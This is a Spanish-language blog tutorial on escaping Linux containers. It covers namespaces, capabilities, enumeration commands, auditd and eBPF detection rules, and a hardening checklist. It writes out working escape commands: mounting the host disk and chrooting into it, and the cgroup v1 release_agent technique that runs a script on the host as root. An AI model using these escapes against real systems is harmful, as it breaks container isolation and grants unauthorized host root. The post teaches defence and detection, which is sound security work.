---
title: "Escapes de Contenedores y Namespaces en Linux: de cap_sys_admin a cgroups y eBPF"
categories: [Ciberseguridad, Red Team]
tags: [Linux, Red Team, Contenedores, Namespaces, Capabilities, eBPF]
date: 2027-01-03
published: true
page_id: 40
---

{% assign _026_enum_ofensiva = site.posts | where: "page_id", 26 | first %}
{% assign _031_evasion_deteccion_opsec = site.posts | where: "page_id", 31 | first %}
{% assign _038_sockets_unix_ipc = site.posts | where: "page_id", 38 | first %}
{% assign _039_capabilities_namespaces = site.posts | where: "page_id", 39 | first %}

Un contenedor en Linux **no es una máquina virtual**: es un proceso normal del host envuelto en **namespaces**, **cgroups**, **capabilities** y filtros **Seccomp/LSM** que limitan qué puede ver y qué *syscalls* puede invocar.

Cuando esa frontera se configura mal —por ejemplo, combinando `--privileged`, `CAP_SYS_ADMIN`, *mounts* compartidos o herencia descuidada de *ambient capabilities*— el aislamiento puede quedar comprometido y permitir acciones sobre el **host**. El resultado concreto depende de los namespaces, el *user namespace*, los dispositivos expuestos y la configuración del kernel.

> **Aviso de laboratorio:** Todas las pruebas, comandos y ejemplos de este artículo deben ejecutarse únicamente en entornos propios, laboratorios controlados o sistemas con autorización explícita por escrito.

### 📋 Ficha Técnica

| Atributo | Detalle |
| :--- | :--- |
| **Entorno** | GNU/Linux (Docker, Podman, containerd, Kubernetes y entornos con `systemd`) |
| **Herramientas** | `capsh`, `mount`, `findmnt`, `lsns`, lectura de `/proc`, `auditd` y sondas `eBPF` |
| **Enfoque** | Fronteras de aislamiento, `PR_CAP_AMBIENT`, escapes vía `cgroup v1` (`release_agent`) y dispositivos, detección en tiempo real y *hardening* |
| **Relación** | Continuación directa de Sockets Unix e IPC Local y Abuso de Capabilities y Namespaces |

## Índice

- [Índice](#índice)
- [1. Fronteras reales de un contenedor: qué aísla cada *namespace*](#1-fronteras-reales-de-un-contenedor-qué-aísla-cada-namespace)
- [2. Enumeración inicial dentro de un contenedor (reconocimiento rápido)](#2-enumeración-inicial-dentro-de-un-contenedor-reconocimiento-rápido)
- [3. Herencia de privilegios con *Ambient Capabilities* (`PR_CAP_AMBIENT`)](#3-herencia-de-privilegios-con-ambient-capabilities-pr_cap_ambient)
  - [Por qué importa en auditorías y contenedores](#por-qué-importa-en-auditorías-y-contenedores)
- [4. Vectores clásicos de escape en laboratorio](#4-vectores-clásicos-de-escape-en-laboratorio)
  - [Vector A: Montaje directo de un disco del host (`/dev/sda1`, `/dev/vda1`)](#vector-a-montaje-directo-de-un-disco-del-host-devsda1-devvda1)
  - [Vector B: Escape vía `cgroup v1` y `release_agent`](#vector-b-escape-vía-cgroup-v1-y-release_agent)
- [5. Detección de alto valor: `auditd` y `eBPF` sobre *syscalls* críticas](#5-detección-de-alto-valor-auditd-y-ebpf-sobre-syscalls-críticas)
  - [Reglas `auditd` de alta fidelidad](#reglas-auditd-de-alta-fidelidad)
  - [Por qué `eBPF` complementa a `auditd` en contenedores](#por-qué-ebpf-complementa-a-auditd-en-contenedores)
- [6. Checklist de *hardening* y cierre](#6-checklist-de-hardening-y-cierre)

<br>

---

<div id="fronteras-aislamiento"></div>

## 1. Fronteras reales de un contenedor: qué aísla cada *namespace*

Para saber si es posible escapar de un contenedor, primero hay que entender **qué mecanismos lo mantienen encerrado** y cuál falla cuando existe una mala configuración:

| Mecanismo | Qué aísla realmente | Qué pasa si se comparte o relaja |
| :--- | :--- | :--- |
| **`pid` namespace** | Visibilidad y numeración de procesos (`PID 1`). | Con `--pid=host` puedes ver procesos y recursos de `/proc`; usar `ptrace` también depende de capacidades, `ptrace_scope` y restricciones de LSM. |
| **`mnt` namespace** | Árbol de puntos de montaje y sistema de archivos. | Con `CAP_SYS_ADMIN` y montajes inseguros puedes montar discos del host o manipular `cgroups`. |
| **`net` namespace** | Interfaces de red, rutas y *abstract sockets*. | Con `--network=host` ves servicios en `localhost` y *abstract sockets* del anfitrión. |
| **`user` namespace** | Mapeo de `UID`/`GID` entre contenedor y host. | Sin `userns` (`0 -> 0`), el `root` del contenedor es el **`root` real del host**. |
| **`cgroup` namespace** | Límites de CPU/memoria y jerarquía de grupos de control. | En determinadas configuraciones de `cgroup v1`, `CAP_SYS_ADMIN` y permisos de escritura pueden permitir abusar de `release_agent`; no existe esa ruta en `cgroup v2`. |

Tal como detallamos en <a href="{{ _039_capabilities_namespaces.url }}" target="_blank" rel="noopener noreferrer">Abuso de Capabilities de Linux y Namespaces en Escalada de Privilegios</a>, el verdadero alcance de cualquier capacidad siempre debe evaluarse junto con `uid_map`, `Seccomp` y `NoNewPrivs`.

<br>

---

<div id="enumeracion-contenedor"></div>

## 2. Enumeración inicial dentro de un contenedor (reconocimiento rápido)

Antes de probar cualquier técnica, sigue la misma filosofía de <a href="{{ _026_enum_ofensiva.url }}" target="_blank" rel="noopener noreferrer">Enumeración Ofensiva y Reconocimiento de Bajo Ruido</a>: valida el entorno en cinco comandos sin hacer ruido innecesario:

```bash
# 1. Revisar capabilities efectivas, NoNewPrivs y modo Seccomp
❯ grep -E '^(Cap|NoNewPrivs|Seccomp)' /proc/self/status

# 2. Comprobar si uid=0 está mapeado al root real del host (0 0 ...)
❯ cat /proc/self/uid_map

# 3. Revisar puntos de montaje sensibles, sockets y cgroups (v1 vs v2)
❯ cat /proc/self/mountinfo | grep -E 'docker\.sock|containerd\.sock|cgroup|/dev/'

# 4. Ver si hay dispositivos de bloque físicos del host expuestos en /dev
❯ ls -la /dev/sd* /dev/nvme* /dev/vd* 2>/dev/null

# 5. Revisar los namespaces activos del proceso actual
❯ ls -la /proc/self/ns/
```

Con esos datos puedes descartar rápidamente falsos positivos y saber si estás frente a:
* Un **socket expuesto** (visto en <a href="{{ _038_sockets_unix_ipc.url }}" target="_blank" rel="noopener noreferrer">Abuso de Sockets Unix e IPC Local en Linux</a>).
* Un contenedor **privilegiado** (`CapEff` completo y `Seccomp: 0`).
* Un entorno con **`CAP_SYS_ADMIN`** sobre `cgroup v1` o dispositivos del host.

<br>

---

<div id="ambient-capabilities"></div>

## 3. Herencia de privilegios con *Ambient Capabilities* (`PR_CAP_AMBIENT`)

Un aspecto poco documentado en guías básicas es cómo las **Ambient Capabilities** permiten que un proceso sin privilegios conserve capacidades a través de un `execve()` hacia **cualquier binario normal**, aunque ese binario **no tenga bit SUID ni `security.capability` en disco**.

Para que una capacidad pueda entrar en el conjunto *Ambient* (vía `prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)`), debe cumplir una regla estricta: **estar presente simultáneamente en `Permitted` e `Inheritable`**.

```bash
# Verificar si el proceso actual tiene capacidades en CapAmb (distinto de 0000000000000000)
❯ grep -E '^(CapInh|CapPrm|CapEff|CapAmb)' /proc/self/status
```

### Por qué importa en auditorías y contenedores

Cuando un *entrypoint*, un *wrapper* propio o una unidad `systemd` con `AmbientCapabilities=` mal acotada asigna capacidades innecesarias (por ejemplo `CAP_NET_RAW`, `CAP_DAC_READ_SEARCH` o `CAP_SYS_ADMIN`) y luego ejecuta una aplicación o *script* normal, **todo el árbol de procesos hijo hereda ese privilegio**, incluidos comandos lanzados por una vulnerabilidad de RCE en una aplicación web.

<br>

---

<div id="vectores-escape"></div>

## 4. Vectores clásicos de escape en laboratorio

En entornos donde el contenedor comparte el *user namespace* del host (`0 -> 0`) y cuenta con `--privileged` o **`CAP_SYS_ADMIN`**, existen dos vectores clásicos de escape que ilustran perfectamente cómo se rompe el aislamiento:

### Vector A: Montaje directo de un disco del host (`/dev/sda1`, `/dev/vda1`)

Si el contenedor puede acceder a dispositivos de bloque físicos y posee `CAP_SYS_ADMIN`, puede montar la partición raíz del host en una carpeta interna y leer o modificar el sistema anfitrión:

```bash
# En un laboratorio con contenedor privilegiado:
❯ mkdir -p /tmp/host_fs
❯ mount /dev/sda1 /tmp/host_fs
❯ chroot /tmp/host_fs /bin/sh
```

### Vector B: Escape vía `cgroup v1` y `release_agent`

En sistemas que aún utilizan **`cgroup v1`** (o modo híbrido), el archivo `release_agent` permite definir un programa que **el kernel del host ejecuta automáticamente como `root`** cuando el último proceso de un `cgroup` termina (siempre que `notify_on_release` esté en `1`):

```bash
# Ejemplo clásico en laboratorio (requiere CAP_SYS_ADMIN + cgroup v1 + uid_map 0->0)
❯ mkdir -p /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
❯ mkdir -p /tmp/cgrp/x
❯ echo 1 > /tmp/cgrp/x/notify_on_release

# Obtener la ruta real del sistema de archivos overlayfs del contenedor en el host
❯ host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
❯ echo "$host_path/cmd" > /tmp/cgrp/release_agent

# Escribir el comando a ejecutar en el host y dispararlo al finalizar una subshell
❯ printf '#!/bin/sh\nid > %s/output\n' "$host_path" > /cmd
❯ chmod a+x /cmd
❯ sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
```

*Nota:* en **`cgroup v2` puro** (por defecto en muchas distribuciones modernas), `release_agent` **no existe**, cerrando por diseño este vector específico. Sin embargo, otros abusos derivados de `CAP_SYS_ADMIN`, montajes compartidos o sysctls escribibles siguen siendo viables.

<br>

---

<div id="deteccion-ebpf"></div>

## 5. Detección de alto valor: `auditd` y `eBPF` sobre *syscalls* críticas

Un error frecuente en detección es vigilar únicamente el nombre de binarios (`setcap`, `mount`, `docker`), algo trivial de evadir usando Python, Perl o un binario renombrado. En línea con <a href="{{ _031_evasion_deteccion_opsec.url }}" target="_blank" rel="noopener noreferrer">Evasión de Detección y OpSec en Linux</a>, la estrategia robusta es vigilar **las llamadas al sistema reales** en el *kernel*:

### Reglas `auditd` de alta fidelidad

```bash
# Vigilar cualquier intento de asignar capacidades extendidas (incluyendo sin usar setcap)
-a always,exit -F arch=b64 -S setxattr,lsetxattr,fsetxattr -k xattr_cap_change

# Vigilar cambios de capabilities en memoria del proceso
-a always,exit -F arch=b64 -S capset -k capset_activity

# Vigilar operaciones mount fuera de contextos esperados
-a always,exit -F arch=b64 -S mount -k container_mount_attempt
```

### Por qué `eBPF` complementa a `auditd` en contenedores

Las herramientas basadas en **`eBPF`** (como Falco, Tracee o Tetragon) permiten inspeccionar **en el propio contexto del *kernel***:
* Si un proceso dentro de un contenedor (`mnt_ns` distinto al del host) invoca `mount`, `unshare` o `setns`.
* Si una *syscall* `setxattr` apunta específicamente al atributo **`security.capability`** (filtrando el ruido de otros atributos extendidos inofensivos).
* Si se escribe un nuevo archivo en `release_agent` o se abre un *socket* Unix sensible (`/var/run/docker.sock`).

<br>

---

<div id="hardening-cierre"></div>

## 6. Checklist de *hardening*

| Medida defensiva | Qué vector bloquea | Implementación típica |
| :--- | :--- | :--- |
| **Eliminar `--privileged`** | Bloquea acceso a dispositivos `/dev/*` y capacidades totales. | Usar `--cap-drop=ALL` y añadir solo lo imprescindible. |
| **Activar `NoNewPrivs`** | Impide ganar privilegios vía SUID o *file capabilities* tras `execve`. | `security_opt: ["no-new-privileges:true"]` o `NoNewPrivileges=yes`. |
| **Migrar a `cgroup v2`** | Elimina por diseño el abuso de `release_agent`. | Configurado por defecto en kernels y distros modernas. |
| **Habilitar `user namespaces`** | Evita que `uid=0` dentro del contenedor sea `root` real del host. | *Rootless* Docker/Podman o mapeo en `/etc/subuid`. |
| **Filtrar con `Seccomp`** | Reduce la superficie de *syscalls* peligrosas (`mount`, `ptrace`, `unshare`). | Perfil `seccomp` por defecto (nunca `unconfined`). |

# Cierre

Los escapes de contenedores raramente dependen de un *zero-day* de kernel: en la inmensa mayoría de auditorías reales, el problema es una **combinación de permisos excesivos** (`CAP_SYS_ADMIN`, *user namespace* compartido, `cgroup v1` o un *socket* montado). Auditar siempre las fronteras en conjunto —y vigilar las *syscalls* con `auditd` y `eBPF`— marca la diferencia entre un aislamiento real y una ilusión de seguridad.
